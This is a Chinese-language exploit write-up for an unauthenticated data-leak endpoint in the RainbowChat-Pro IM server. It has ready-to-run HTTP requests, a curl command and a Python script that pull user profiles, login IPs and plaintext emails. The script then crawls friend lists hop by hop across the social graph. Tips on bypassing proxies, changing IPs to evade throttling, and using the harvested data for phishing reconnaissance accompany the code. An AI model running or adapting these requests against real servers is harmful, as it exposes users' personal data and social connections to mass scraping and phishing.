# RainbowChat /rainbowchat-pro/rest_post 非预期读取 IM 用户资料 / 好友名单

## 前置条件
- 能直连目标 IM 域名的 443（本机/容器有代理时必须 bypass：curl `--noproxy '*'`，requests 传 `proxies={"http":None,"https":None}`）
- 无需任何账号、Cookie、Token、Referer
- `Content-Type: application/json`
- 外层固定字段：`processorId` / `jobDispatchId` / `actionId` / `newData` / `oldData`
- **`newData` 的形态按 action 不同**：actionId=23/8 是「JSON 对象的文本字符串」；actionId=7 直接是「uid 文本字符串」。传错形态是最常见的失败点。

## 端点
```
POST https://<TARGET>/rainbowchat-pro/rest_post
```

## 第一枪：随机找人（一次 10 条完整 UserEntity）
`actionId=23`，`jobDispatchId=3`，`local_uid` 随便填：
```http
POST /rainbowchat-pro/rest_post HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"processorId":1008,"jobDispatchId":3,"actionId":23,"newData":"{\"local_uid\":\"906754996731641857\",\"sex_condition\":\"-1\",\"online_condition\":\"-1\"}","oldData":""}
```
实测回显（脱敏）：
```json
HTTP/1.1 200
{"success":true,"returnValue":"[{\"latest_login_ip\":\"172.18.0.1\",\"latest_login_time\":\"1781664968947\",\"nickname\":\"<masked>\",\"register_time\":\"2026-05-28 15:22\",\"user_mail\":\"a***@qq.com\",\"user_sex\":\"1\",\"user_uid\":\"406882\"}, {\"user_mail\":\"b***@qq.com\",\"user_uid\":\"7378070\"}, ...共10条...]"}
```

## 第二枪：按 uid 精确查（任意 my_uid 均可）
`actionId=8`，`jobDispatchId=3`，`friend_uid` 填第一枪拿到的 uid：
```http
POST /rainbowchat-pro/rest_post HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"processorId":1008,"jobDispatchId":3,"actionId":8,"newData":"{\"my_uid\":\"406882\",\"friend_uid\":\"7378070\",\"use_mail\":\"0\",\"friend_mail\":\"\"}","oldData":""}
```
实测回显（脱敏）：
```json
HTTP/1.1 200
{"success":true,"returnValue":"{\"nickname\":\"<masked>\",\"latest_login_ip\":\"172.18.0.1\",\"register_time\":\"2026-08-30 15:52\",\"user_mail\":\"b***@qq.com\",\"user_uid\":\"7378070\"}","code":-1}
```
> 注意 `code:-1` 是业务层噪声，`success:true` 且 returnValue 有真实 UserEntity 即成立。

## 第三枪：任意 uid 的好友名单（actionId=7，jobDispatchId=2，明文邮箱）
语义是「取该 uid 的好友列表」。`newData` **直接放 uid 字符串**（不是对象、不是 `{}`），`jobDispatchId` 换成 **2**：
```http
POST /rainbowchat-pro/rest_post HTTP/2
Host: <TARGET>
Content-Type: application/json
User-Agent: okhttp/3.12.0

{"processorId":1008,"jobDispatchId":2,"actionId":7,"newData":"406882","oldData":""}
```
实测回显（HTTP/2 200，邮箱/昵称/签名已脱敏）：
```json
{"success":true,"returnValue":"[{\"friendMobileNum\":\"\",\"friendMoreDesc\":\"\",\"friendPicFileName\":\"\",\"friendRemark\":\"\",\"liveStatus\":1,\"man\":true,\"nickNameWithRemark\":\"<masked>\",\"nickname\":\"<masked>\",\"online\":true,\"userAvatarFileName\":\"400215_1301...a852.jpg\",\"user_mail\":\"3***@qq.com\",\"user_sex\":\"1\",\"user_uid\":\"400215\",\"whatsUp\":\"<masked>\"}]","code":-1}
```
要点：
- **邮箱是未脱敏完整明文**（本条目示例已按入库规范打码，现场会看到完整 local part），与 actionId=23/8 的 `a***@qq.com` 形成实质差异；
- 返回的是**好友关系边**：拿到 400215 后可以再以 `newData="400215"` 扩展下一跳，沿社交图批量扩散；
- 额外字段：`online` / `liveStatus` / `man` / `userAvatarFileName` / `whatsUp` / `nickNameWithRemark` / `friendRemark` / `friendMobileNum` / `friendPicFileName`（本次实测后几项为空串）；
- `code:-1` 同样是业务层噪声，以 `success:true` + 非空 returnValue 为准。

curl 版（可直连复现）：
```bash
cat > s.json <<'EOF'
{"processorId":1008,"jobDispatchId":2,"actionId":7,"newData":"<UID>","oldData":""}
EOF
curl -sS --noproxy '*' -H "Content-Type: application/json" \
  -A "okhttp/3.12.0" --data-binary @s.json \
  https://<TARGET>/rainbowchat-pro/rest_post
```

## 复现脚本
```python
#!/usr/bin/env python3
# RainbowChat /rainbowchat-pro/rest_post 非预期用户资料 / 好友名单读取
import json, sys, requests
requests.packages.urllib3.disable_warnings()

TARGET = sys.argv[1] if len(sys.argv) > 1 else "https://<TARGET>"
URL = TARGET.rstrip("/") + "/rainbowchat-pro/rest_post"
HDR = {"Content-Type": "application/json", "User-Agent": "okhttp/3.12.0"}

def call(action_id, job_id, new_data):
    body = {
        "processorId": 1008,
        "jobDispatchId": job_id,
        "actionId": action_id,
        "newData": new_data,          # actionId=7 传 uid 文本；23/8 传 json.dumps(obj)
        "oldData": "",
    }
    r = requests.post(URL, headers=HDR, data=json.dumps(body, ensure_ascii=False),
                      timeout=15, verify=False, proxies={"http": None, "https": None})
    print(f"[*] actionId={action_id} job={job_id} -> HTTP {r.status_code} / {len(r.content)}B")
    j = r.json()
    rv = j.get("returnValue")
    if isinstance(rv, str):
        try:
            rv = json.loads(rv)
        except Exception:
            pass
    return j, rv

def mask(mail):
    if not mail or "@" not in mail:
        return mail
    u, d = mail.split("@", 1)
    return (u[:1] + "***@" + d) if u else mail

def main():
    # 1) 随机找人
    j1, rv1 = call(23, 3, json.dumps({"local_uid": "906754996731641857",
                                      "sex_condition": "-1", "online_condition": "-1"}))
    rows = rv1 if isinstance(rv1, list) else ([rv1] if rv1 else [])
    print(f"[+] 拿到 {len(rows)} 条 UserEntity")
    for u in rows:
        print("   ", u.get("user_uid"), u.get("nickname"), mask(u.get("user_mail")),
              u.get("register_time"), u.get("latest_login_ip"))
    if not rows:
        print("[-] 无 returnValue：多半是 processorId/jobDispatchId 不对，或 newData 形态错")
        return
    seed = rows[0].get("user_uid")

    # 2) 好友名单（jobDispatchId=2，newData 直接是 uid 文本）
    j3, rv3 = call(7, 2, seed)
    print(f"[+] uid={seed} 好友名单:",
          json.dumps(rv3, ensure_ascii=False)[:1200] if rv3 else "空")

    # 3) 以第一枪任一 uid 做 actionId=8 交叉校验（结构一致即非缓存/假数据）
    j2, rv2 = call(8, 3, json.dumps({"my_uid": "406882", "friend_uid": seed,
                                     "use_mail": "0", "friend_mail": ""}))
    print("[+] actionId=8 回显:", json.dumps(rv2, ensure_ascii=False) if rv2 else "空")

if __name__ == "__main__":
    main()
```

## 判据（同时满足才写实锤）
1. 零凭证 POST 返回 `HTTP 200` + `success:true` + 非空 `returnValue`；
2. actionId=23：`returnValue` 二次解析后元素含 `user_uid` / `user_mail` / `register_time` / `latest_login_ip`；
3. actionId=8：按 `friend_uid` 取回的记录与 actionId=23 列表里同 uid 那条逐字段一致（自证非缓存/假数据）；
4. actionId=7：`returnValue` 元素为该 seed uid 的好友，含 `user_uid` + 明文 `user_mail` + `online`/`liveStatus`。交叉自证方式：把返回的 `user_uid` 再喂 actionId=8 回读，昵称应一致（注意 actionId=8 的邮箱是脱敏的，不要拿邮箱明文比对）。

## 失败时的常见原因
- **actionId=7 把 newData 传成对象或 `{}`** → 无好友数据/空数组；必须传纯 uid 文本；
- **jobDispatchId 串了**：23/8 用 3、7 用 2，写错动作会落到别的业务分支；
- `Content-Type` 不是 `application/json`（如 form-urlencoded）→ 4xx 或空响应；
- 走了本地代理 → 返回代理/网关页（必须 `--noproxy '*'`）；
- 三元组错：因部署而异，先抓真实客户端包或反编译恢复（本例 1008 系列来自 iOS 客户端 capstone 反汇编）；
- 连打触发超时（实测 actionId=7 第二次 20s 0 字节）→ 拉大间隔、退避或换 IP，别当接口不存在；
- `local_uid` / `my_uid` 不必是真实 uid，实测任意数字串均可，先做无副作用验证。

## 泄露面与影响
- 用户资料：`user_uid`、`nickname`、`user_mail`、`user_sex`、`register_time`、`latest_login_time`、`latest_login_ip`（邮箱脱敏；`userPsw`、`phoneNum` 为空）
- 好友名单（actionId=7）：好友 `user_uid`、`nickname`、**未脱敏 `user_mail`**、`user_sex`、`online`、`liveStatus`、`userAvatarFileName`、`whatsUp`
- 可批量翻：actionId=23 拿一批 uid → actionId=7 取每个 uid 的好友名单 → 沿关系边逐跳扩散，等价于全站 IM 用户目录 + 社交图谱导出；也可作凭据复用验证/钓鱼前的邮箱与实名线索收集。